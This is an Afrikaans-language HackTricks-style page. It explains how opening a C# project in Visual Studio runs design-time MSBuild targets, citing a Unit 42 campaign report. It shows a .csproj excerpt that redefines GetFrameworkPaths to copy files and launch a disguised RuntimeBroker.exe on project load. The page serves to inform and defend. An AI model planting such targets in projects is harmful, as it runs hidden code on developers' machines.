# <span class="translation-source-anchor" id="visual-studio-project-design-time-msbuild-execution"></span>MSBuild-uitvoering tydens ontwerptyd in Visual Studio-projekte

{{#include ../banners/hacktricks-training.md}}

Om ’n C#-projek in Visual Studio oop te maak, is nie ’n passiewe leeshandeling nie. Die bouproses tydens ontwerptyd roep benoemde MSBuild-teikens aan om IntelliSense, verwysings en ontfouting te initialiseer **voordat** die ontwikkelaar Bou of Laat loop kies. `GetFrameworkPaths` is een van dié teikens. ’n Projek wat dit herdefinieer, kan veroorsaak dat die laai van die projek kode in die gebruiker se konteks uitvoer, sonder dat ’n afsonderlike klik op ’n loonvrag nodig is.<sup>[[1]](#references)[[2]](#references)</sup>

Die projek wat gerapporteer is, het hulpbronlêers verklaar en toe `MakeDir`, `Copy` en `Exec` binne sy vervangende teiken gebruik om ’n payload wat in dieselfde gids geplaas is, voor te berei en te begin. Hierdie verkorte uittreksel behou die uitvoeringspad wat in Figuur 6 van die bron getoon word; dit hoort binne ’n `.csproj`, nie in ’n selfstandige XML-lêer nie.<sup>[[1]](#references)</sup>

```xml
<ItemGroup>
  <ResourceFiles Include="Resources\**\*.*" />
</ItemGroup>
<Target Name="GetFrameworkPaths">
  <MakeDir Directories="$(LocalAppData)\Microsoft\RuntimeBrokers" />
  <Copy SourceFiles="@(ResourceFiles)"
        DestinationFolder="$(LocalAppData)\Microsoft\RuntimeBrokers\%(RecursiveDir)"
        SkipUnchangedFiles="true" />
  <Exec Command='start "" "$(LocalAppData)\Microsoft\RuntimeBrokers\RuntimeBroker.exe"' />
</Target>
```

**Invoerorde is belangrik:** MSBuild gebruik die *laaste* definisie van ’n teiken. Dit is nie gewaarborg dat ’n teiken wat in ’n projeklêer geskryf is, die Microsoft-teiken vervang as ’n latere invoer dit herdefinieer nie. SDK-stylprojekte wat `<Project Sdk="...">` gebruik, voer SDK-teikens implisiet ná die projekliggaam in, dus ondersoek die geëvalueerde invoervolgorde eerder as om aan te neem dat hierdie presiese oorheersing in elke projek werk. `MSBuild.exe -preprocess:expanded.xml project.csproj` brei invoere uit sonder om die projek te bou en kan help om die effektiewe teikendefinisie op te spoor.<sup>[[3]](#references)[[4]](#references)</sup>

Dit is ’n uitvoeringsoppervlak vir ontwikkelaarprojekte, nie ’n VSIX-uitbreidingsinstallasie nie, en op sigself ook nie ’n voorregte-eskalasie nie. As die opgevoerde uitvoerbare lêer ’n kwaadwillige aangrensende `.exe.config`-lêer of DLL gebruik, gaan voort met [AppDomainManager-kaping en DLL-sylaai](../windows-hardening/windows-local-privilege-escalation/dll-hijacking/).

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Unit 42 - Blinder Tunnel-veldtog teiken Irakse infrastruktuur](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)
- [2] [Microsoft Learn - Visual Studio-integrasie (MSBuild)](https://learn.microsoft.com/en-us/visualstudio/msbuild/visual-studio-integration-msbuild?view=visualstudio)
- [3] [Microsoft Learn - MSBuild-teikens](https://learn.microsoft.com/en-us/visualstudio/msbuild/msbuild-targets)
- [4] [Microsoft Learn - MSBuild-opdragreëlverwysing](https://learn.microsoft.com/en-us/visualstudio/msbuild/msbuild-command-line-reference?view=visualstudio)

{{#include ../banners/hacktricks-training.md}}
